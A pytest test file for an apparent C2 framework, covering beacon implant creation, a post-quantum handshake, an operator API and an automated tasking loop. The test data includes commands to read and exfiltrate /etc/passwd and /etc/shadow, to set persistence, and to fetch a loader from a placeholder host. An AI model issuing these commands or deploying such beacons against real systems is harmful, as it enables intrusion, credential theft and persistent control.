"""Unified beaconing contract: PQ protocol, registry, creator, auto_loop e2e."""

from __future__ import annotations

import base64
import json
import threading
import time
from pathlib import Path

import pytest
from flask import Flask

from modules.beacon_creator import BeaconCreationError, create_beacon
from modules.beacon_protocol import (
    DIRECTION_BEACON_TO_C2,
    DIRECTION_C2_TO_BEACON,
    ProtocolError,
    ReplayWindow,
    ServerIdentity,
    open_frame,
    parse_ratchet_header,
    ratchet_for_session,
    ratchet_header,
    respond_handshake,
    seal_frame,
    start_handshake,
)
from modules.beacon_registry import list_beacons, load_catalog, resolve_beacon, validate_catalog


def _seal_ratchet(ratchet, payload: bytes, direction: int, aad: bytes = b"") -> bytes:
    epoch, counter = ratchet.send_coordinates()
    header = ratchet_header(direction, epoch, counter)
    _, _, blob = ratchet.seal(payload, aad=header + aad)
    return header + blob


def _open_ratchet(ratchet, frame: bytes, direction: int, aad: bytes = b"") -> bytes:
    header, got_direction, epoch, counter, blob = parse_ratchet_header(frame)
    assert got_direction == direction
    return ratchet.open(epoch, counter, blob, aad=header + aad)


def test_registry_catalog_is_valid_and_contains_all_families():
    cat = load_catalog()
    assert (
        validate_catalog(
            {"version": 1, "protocol": cat["protocol"], "defaults": cat["defaults"], "beacons": cat["beacons"]}
        )
        == []
    )
    ids = {row["id"] for row in list_beacons(enabled_only=True)}
    assert {
        "go_linux",
        "go_windows",
        "go_macos",
        "beacon_windows",
        "blacksandbeacon_linux",
        "compressloader_windows",
        "blacksandbeacon_fileless_linux",
    } <= ids
    assert all(row["supported_protocols"] == ["hybrid_pq"] for row in list_beacons(enabled_only=True))
    resolved = resolve_beacon("go_linux", payload={"lhost": "192.0.2.10", "c2_port": 4444})
    assert resolved["protocol"]["id"] == "lazybeacon/2"
    assert resolved["protocol"]["allow_legacy_fallback"] is False


def test_protocol_hybrid_pq_roundtrip_and_replay_fencing():
    identity = ServerIdentity.generate()
    initiator = start_handshake(identity.public_bytes)
    hello = initiator.hello()
    reply, server_keys = respond_handshake(hello, identity)
    client_keys = initiator.finish(reply)
    assert client_keys == server_keys
    assert client_keys.kem_suite == "X25519+ML-KEM-768"
    frame = seal_frame(client_keys, DIRECTION_BEACON_TO_C2, 7, b"report")
    replay = ReplayWindow()
    assert open_frame(server_keys, DIRECTION_BEACON_TO_C2, frame, replay=replay) == b"report"
    with pytest.raises(ProtocolError):
        open_frame(server_keys, DIRECTION_BEACON_TO_C2, frame, replay=replay)
    with pytest.raises(ProtocolError):
        open_frame(server_keys, DIRECTION_C2_TO_BEACON, frame)
    bad = bytearray(seal_frame(server_keys, DIRECTION_C2_TO_BEACON, 1, b"cmd"))
    bad[-1] ^= 1
    with pytest.raises(ProtocolError):
        open_frame(client_keys, DIRECTION_C2_TO_BEACON, bytes(bad))


def test_protocol_server_authentication_fails_closed():
    identity = ServerIdentity.generate()
    pin = identity.public_bytes
    hello = start_handshake(pin).hello()
    with pytest.raises(ProtocolError):
        respond_handshake(hello)
    reply, _ = respond_handshake(hello, identity)
    with pytest.raises(ProtocolError):
        start_handshake().finish(reply)
    with pytest.raises(ProtocolError):
        start_handshake(ServerIdentity.generate().public_bytes).finish(reply)
    parsed = json.loads(reply)
    missing = dict(parsed)
    missing.pop("auth")
    with pytest.raises(ProtocolError):
        start_handshake(pin).finish(json.dumps(missing).encode())
    tampered = dict(parsed)
    raw_auth = bytearray(base64.b64decode(tampered["auth"]))
    raw_auth[0] ^= 1
    tampered["auth"] = base64.b64encode(bytes(raw_auth)).decode()
    with pytest.raises(ProtocolError):
        start_handshake(pin).finish(json.dumps(tampered).encode())
    other_hello = start_handshake(pin).hello()
    mitm_reply, _ = respond_handshake(other_hello, ServerIdentity.generate())
    with pytest.raises(ProtocolError):
        start_handshake(pin).finish(mitm_reply)
    low_hello = json.loads(start_handshake(pin).hello())
    low_hello["x25519"] = base64.b64encode(b"\x00" * 32).decode()
    with pytest.raises(ProtocolError):
        respond_handshake(json.dumps(low_hello).encode(), identity)


def test_server_identity_file_is_private_and_rotatable(tmp_path):
    from modules.beacon_protocol import ServerIdentity

    path = tmp_path / "identity.json"
    identity = ServerIdentity.load_or_create(path)
    assert identity.public_bytes != b"\x00" * 32
    assert path.stat().st_mode & 0o777 == 0o600
    assert ServerIdentity.load(path).public_bytes == identity.public_bytes
    rotated = ServerIdentity.load_or_create(path, rotate=True)
    assert rotated.public_bytes != identity.public_bytes
    path.chmod(0o644)
    with pytest.raises(ProtocolError):
        ServerIdentity.load(path)


def test_protocol_rejects_legacy_or_malformed_handshake():
    identity = ServerIdentity.generate()
    with pytest.raises(ProtocolError):
        respond_handshake(b"not-json", identity)
    initiator = start_handshake(identity.public_bytes)
    hello = json.loads(initiator.hello())
    hello["kem"] = "RSA-1024"
    with pytest.raises(ProtocolError):
        respond_handshake(json.dumps(hello).encode(), identity)


def test_creator_rejects_legacy_crypto_and_unknown_family():
    payload = {"lhost": "192.0.2.10", "c2_port": 4444, "http_port": 8080}
    with pytest.raises(BeaconCreationError):
        create_beacon({"beacon_id": "go_linux", "protocol": "legacy"}, payload=payload, persist=False)
    with pytest.raises(BeaconCreationError):
        create_beacon({"beacon_id": "nope"}, payload=payload, persist=False)


@pytest.mark.parametrize(
    "beacon_id,platform,family,kind",
    [
        ("go_linux", "linux", "go", "go"),
        ("go_windows", "windows", "go", "go"),
        ("go_macos", "macos", "go", "go"),
        ("beacon_windows", "windows", "beacon", "c_beacon"),
        ("blacksandbeacon_linux", "linux", "blacksandbeacon", "c_elf"),
        ("compressloader_windows", "windows", "compressloader", "compressloader"),
        ("blacksandbeacon_fileless_linux", "linux", "fileless", "fileless"),
    ],
)
def test_creator_descriptor_for_every_beacon_family(tmp_path, beacon_id, platform, family, kind):
    payload = {"lhost": "192.0.2.10", "c2_port": 4444, "http_port": 8080, "rhost": "192.0.2.50"}
    desc = create_beacon(
        {"beacon_id": beacon_id, "client_id": f"{beacon_id}_c1"},
        payload=payload,
        sessions_dir=tmp_path,
    )
    assert desc["beacon_id"] == beacon_id
    assert desc["platform"] == platform
    assert desc["family"] == family
    assert desc["protocol"]["mode"] == "hybrid_pq"
    assert desc["build"]["kind"] == kind
    assert isinstance(desc["build"]["argv"], list)
    assert desc["delivery"]["one_liner"]
    assert Path(desc["descriptor_path"]).is_file()


def test_flask_catalog_create_and_handshake(monkeypatch, tmp_path):
    from lazyc2.blueprints.beacon_creator import beacon_creator_bp

    from lazyc2.security.csrf import CSRFPolicy

    monkeypatch.setattr("lazyc2.security.auth.check_auth", lambda u, p: True)
    app = Flask(__name__)
    app.config["TESTING"] = True
    app.config["SESSIONS_DIR"] = str(tmp_path)
    app.config["LAZYOWN_CSRF_POLICY"] = CSRFPolicy()
    app.config["LAZYOWN_CSRF_ENABLED_FN"] = lambda: True
    app.config["LAZYOWN_CSRF_BASIC_AUTH_FN"] = lambda: True
    beacon_creator_bp._got_registered_once = False
    app.register_blueprint(beacon_creator_bp)
    client = app.test_client()
    headers = {"Authorization": "Basic " + base64.b64encode(b"op:secret").decode()}
    cat = client.get("/api/beacons/catalog", headers=headers)
    assert cat.status_code == 200
    assert "go_linux" in {row["id"] for row in cat.get_json()["beacons"]}
    created = client.post(
        "/api/beacons/create",
        headers=headers,
        json={"beacon_id": "go_linux", "client_id": "flask_b1", "lhost": "192.0.2.10"},
    )
    assert created.status_code == 201
    assert created.get_json()["protocol"]["id"] == "lazybeacon/2"
    bad = client.post("/api/beacons/create", headers=headers, json={"beacon_id": "go_linux", "protocol": "legacy"})
    assert bad.status_code == 400
    listed = client.get("/api/beacons/created", headers=headers)
    assert listed.status_code == 200
    assert listed.get_json()["descriptors"][0]["client_id"] == "flask_b1"
    filename = listed.get_json()["descriptors"][0]["file"]
    downloaded = client.get(f"/api/beacons/created/{filename}", headers=headers)
    assert downloaded.status_code == 200
    assert downloaded.get_json()["beacon_id"] == "go_linux"
    deleted = client.delete(f"/api/beacons/created/{filename}", headers=headers)
    assert deleted.status_code == 200
    from modules.lazybeacon_server import server_identity_for_config

    identity = server_identity_for_config(app.config)
    initiator = start_handshake(identity.public_bytes)
    hello = initiator.hello()
    hs = client.post("/api/beacon/handshake", data=hello)
    assert hs.status_code == 200
    body = hs.get_json()
    assert body["session_id"]
    assert "session" not in body and "keys" not in body
    reply = body["reply_b64"]
    keys = initiator.finish(base64.b64decode(reply))
    assert keys.kem_suite == "X25519+ML-KEM-768"


def _responder(sessions: Path, client_id: str, platform: str, stop: threading.Event) -> None:
    """Act like a live beacon: consume queued commands and append evidence."""
    history = sessions / f"{client_id}.records.jsonl"
    queue = sessions / f"cmd_{client_id}.json"
    answered: set[str] = set()
    output_linux = {
        "uname -a": "Linux victim 6.1.0 #1 SMP",
        "hostname": "victim",
        "pwd": "/root",
        "ls -la /etc": "-rw-r--r-- 1 root root /etc/passwd",
        "cat /etc/passwd": "root:x:0:0:root:/root:/bin/sh",
        "netconfig:": "inet 10.0.0.5",
        "softenum:": "uid=0(root) gid=0(root)",
        "discover:": "uid=0(root) gid=0(root)",
        "portscan:": "uid=0(root) gid=0(root)",
        "escalatelin:": "uid=0(root) gid=0(root)",
        "exfil:/etc/passwd": "root:x:0:0:root:/root:/bin/sh",
        "exfil:/etc/shadow": "root:$6$hash:19000:0:99999:7:::",
        "persist:": "uid=0(root)",
    }
    output_windows = {
        "whoami /all": "nt authority\\system",
        "net user": "User accounts for \\\\VICTIM\n\n----\nAdministrator",
        "dir %USERPROFILE%\\Desktop": " Volume in drive C\n <DIR> .",
        "ipconfig /all": "Windows IP Configuration\nIPv4 Address. . . : 10.0.0.5",
        "bof:probofs_sudo": "nt authority\\system",
        "blister:load": "nt authority\\system",
        "discover:": "nt authority\\system",
        "portscan:": "nt authority\\system",
        "softenum:": "nt authority\\system",
        "netconfig:": "Windows IP Configuration",
        "escalatelin:": "nt authority\\system",
        "exfil:%USERPROFILE%\\Desktop": "nt authority\\system",
        "persist:": "nt authority\\system",
    }
    table = output_windows if platform == "windows" else output_linux
    while not stop.is_set():
        try:
            if queue.is_file():
                for command in json.loads(queue.read_text(encoding="utf-8")):
                    if command in answered:
                        continue
                    answered.add(command)
                    out = table.get(command)
                    if out is None:
                        if command.startswith("cat "):
                            out = "root:x:0:0:root:/root:/bin/sh"
                        else:
                            out = "nt authority\\system" if platform == "windows" else "uid=0(root) gid=0(root)"
                    row = {"client_id": client_id, "client": platform, "command": command, "output": out}
                    with history.open("a", encoding="utf-8") as handle:
                        handle.write(json.dumps(row) + "\n")
        except (OSError, ValueError):
            pass
        time.sleep(0.005)


@pytest.mark.parametrize("platform", ["linux", "windows"])
def test_auto_loop_beacon_runs_complete_itinerary(tmp_path, monkeypatch, platform):
    from modules import lazy_runner

    sessions = tmp_path / "sessions"
    sessions.mkdir()
    client_id = f"auto_{platform}_beacon"
    history = sessions / f"{client_id}.records.jsonl"
    initial = {
        "client_id": client_id,
        "client": platform,
        "command": "id",
        "output": "uid=0(root) gid=0(root)" if platform == "linux" else "nt authority\\system",
    }
    history.write_text(json.dumps(initial) + "\n", encoding="utf-8")
    stop = threading.Event()
    thread = threading.Thread(target=_responder, args=(sessions, client_id, platform, stop), daemon=True)
    thread.start()
    try:
        summary = lazy_runner.run_loop_command(
            None,
            {"sessions_dir": str(sessions), "beacon_loop_interval_sec": 0.02},
            f"--beacon {client_id} --beacon-platform {platform} --rounds 12 --plain --no-preflight exfil loot and persist",
            "auto_loop",
        )
    finally:
        stop.set()
        thread.join(timeout=2)
    assert summary.get("beacon_loop_ok") is True, summary
    assert summary.get("verdict") == "success", summary
    assert summary.get("status") == "done"
    queued = summary.get("commands_queued") or []
    if platform == "linux":
        assert "discover:" in queued or any(c.startswith(("cat ", "id", "uname", "hostname")) for c in queued)
        assert "persist:" in queued
        assert any(c.startswith("exfil:") or c.startswith("cat ") for c in queued)
    else:
        assert any(c in queued for c in ("whoami /all", "net user", "bof:probofs_sudo"))
        assert "persist:" in queued
    assert not json.loads((sessions / f"beacon_loop_plan_{client_id}.json").read_text(encoding="utf-8"))["queued"] == []


def test_beaconing_config_section_and_single_home(tmp_path, monkeypatch):
    from modules import orchestrator_config as config

    monkeypatch.setattr(config, "ORCHESTRATOR_YAML_PATH", Path("config/orchestrator.yaml").resolve())
    config.reload()
    resolved = config.beaconing_config()
    assert resolved["enabled"] is True
    assert resolved["protocol"] == "hybrid_pq"
    assert resolved["allow_legacy_fallback"] is False
    assert resolved["default_beacon"] == "go_linux"
    assert Path(resolved["catalogue"]).is_file()


def test_macos_gym_contract_and_go_cross_build(tmp_path):
    import shutil

    from modules import macos_gym

    state = macos_gym.status({"macos_gym": {"image": str(tmp_path / "missing.qcow2"), "arch": "arm64"}})
    assert state["gym"] == "macos_go_beacon"
    assert state["scenario"] == "macos-beacon"
    assert state["image_ready"] is False
    assert state["ready"] is False
    if shutil.which("go") is None:
        pytest.skip("go toolchain unavailable")
    result = macos_gym.build_go_beacon({"lhost": "192.0.2.10", "c2_port": 4444}, sessions_dir=tmp_path, arch="arm64")
    assert result["success"] is True, result
    assert Path(result["binary"]).is_file()
    assert result["descriptor"]["protocol"]["id"] == "lazybeacon/2"
    assert result["sha256"] and len(result["sha256"]) == 64


def test_go_protocol_source_uses_post_quantum_kem():
    root = Path(__file__).resolve().parent.parent
    for rel in ("sessions/implant/beacon_protocol.go", "sessions/beacon_protocol.go"):
        text = (root / rel).read_text(encoding="utf-8")
        assert "crypto/mlkem" in text
        assert "X25519+ML-KEM-768" in text
        assert "AES-256-GCM" in text or "aes.NewCipher" in text
        assert "beaconProtocolMagic" in text


def test_lazybeacon_server_poll_and_report_frames(tmp_path, monkeypatch):
    from flask import Flask

    from lazyc2.blueprints.beacon_creator import beacon_creator_bp
    from modules.beacon_protocol import start_handshake
    from modules.lazybeacon_server import server_identity_for_config

    monkeypatch.setattr("lazyc2.security.auth.check_auth", lambda u, p: True)
    sessions = tmp_path / "sessions"
    sessions.mkdir()
    client_id = "lb2_c_test"
    (sessions / f"cmd_{client_id}.json").write_text(json.dumps(["id"]), encoding="utf-8")
    app = Flask(__name__)
    app.config.update(TESTING=True, SESSIONS_DIR=str(sessions))
    beacon_creator_bp._got_registered_once = False
    app.register_blueprint(beacon_creator_bp)
    client = app.test_client()
    identity = server_identity_for_config(app.config)
    initiator = start_handshake(identity.public_bytes)
    hs = client.post(
        "/api/beacon/handshake",
        data=initiator.hello(),
        headers={"X-LazyBeacon-Client": client_id},
    )
    assert hs.status_code == 200, hs.get_json()
    body = hs.get_json()
    keys = initiator.finish(base64.b64decode(body["reply_b64"]))
    client_ratchet = ratchet_for_session(keys, "initiator")
    sid = body["session_id"]
    poll = client.get(
        f"/api/lazybeacon/poll/{client_id}",
        headers={"X-LazyBeacon-Session": sid},
    )
    assert poll.status_code == 200
    assert poll.mimetype == "application/octet-stream"
    assert _open_ratchet(client_ratchet, poll.data, DIRECTION_C2_TO_BEACON) == b"id"
    report = {"client": client_id, "command": "id", "output": "uid=0(root) gid=0(root)", "cmd_id": ""}
    frame = _seal_ratchet(client_ratchet, json.dumps(report).encode(), DIRECTION_BEACON_TO_C2)
    posted = client.post(
        f"/api/lazybeacon/report/{client_id}",
        data=frame,
        headers={"X-LazyBeacon-Session": sid, "Content-Type": "application/octet-stream"},
    )
    assert posted.status_code == 200, posted.get_json()
    history = sessions / f"{client_id}.records.jsonl"
    assert history.is_file()
    record = json.loads(history.read_text(encoding="utf-8").splitlines()[-1])
    assert record["client_id"] == client_id and record["output"].startswith("uid=0")
    assert json.loads((sessions / f"cmd_{client_id}.json").read_text()) == []
    replay = client.post(
        f"/api/lazybeacon/report/{client_id}",
        data=frame,
        headers={"X-LazyBeacon-Session": sid, "Content-Type": "application/octet-stream"},
    )
    assert replay.status_code == 400
    unknown = client.get(f"/api/lazybeacon/poll/{client_id}", headers={"X-LazyBeacon-Session": "nope"})
    assert unknown.status_code == 401
    app.config["LAZYOWN_BEACON_POLL_HOOK"] = lambda cid: "echo hook"
    (sessions / f"cmd_{client_id}.json").write_text(json.dumps(["next"]), encoding="utf-8")
    hooked = client.get(
        f"/api/lazybeacon/poll/{client_id}",
        headers={"X-LazyBeacon-Session": sid},
    )
    assert hooked.status_code == 200
    assert _open_ratchet(client_ratchet, hooked.data, DIRECTION_C2_TO_BEACON) == b"echo hook"


def test_c_beacons_use_lazybeacon_pq_sources():
    root = Path(__file__).resolve().parent.parent
    beacon_root = root / "external" / ".exploit" / "beacon"
    bsb_root = root / "external" / ".exploit" / "blacksandbeacon"
    for rel in ("lb2/lb2.c", "lb2/curve25519-donna.c", "lb2/common/sha2.c", "lb2/mlkem/kem.c"):
        assert (beacon_root / rel).is_file(), rel
        assert (bsb_root / "include" / rel).is_file(), rel
    builder_src = (beacon_root / "gen_beacon.sh").read_text(encoding="utf-8")
    template_src = (beacon_root / "templates" / "beacon.c.in").read_text(encoding="utf-8")
    assert "lb2/lb2.c" in builder_src
    assert "lb2.h" in template_src and "lb2_send_report" in template_src
    assert 'aes_key_hex = "' not in builder_src
    bsb_src = (bsb_root / "beacons" / "v4" / "beacon.c").read_text(encoding="utf-8")
    assert "bsb_lb2_handshake" in bsb_src
    assert "lb2_ratchet_open_frame" in bsb_src and "lb2_ratchet_seal_frame" in bsb_src
    bsb_cfg = (bsb_root / "include" / "config.c").read_text(encoding="utf-8")
    assert "protocol" in bsb_cfg and "lazybeacon" in bsb_cfg.lower()
    server_src = (bsb_root / "c2" / "server.py").read_text(encoding="utf-8")
    assert "generate_private_key" in server_src and "ec.SECP256R1()" in server_src
    assert "rsa.generate_private_key" not in server_src


def test_lazybeacon_ack_matches_bof_base_command(tmp_path):
    from modules.lazybeacon_server import _ack_command, _read_queue

    config = {"SESSIONS_DIR": str(tmp_path)}
    queue_path = tmp_path / "cmd_beacon_b1.json"
    full = "bof:https://192.0.2.10:4444/bof/blister_loader http://192.0.2.10:8080/bof/blister.sys,blister"
    queue_path.write_text(json.dumps([full, "whoami /all"]), encoding="utf-8")
    assert _ack_command(config, "beacon_b1", "bof:https://192.0.2.10:4444/bof/blister_loader") is True
    assert _read_queue(queue_path) == ["whoami /all"]
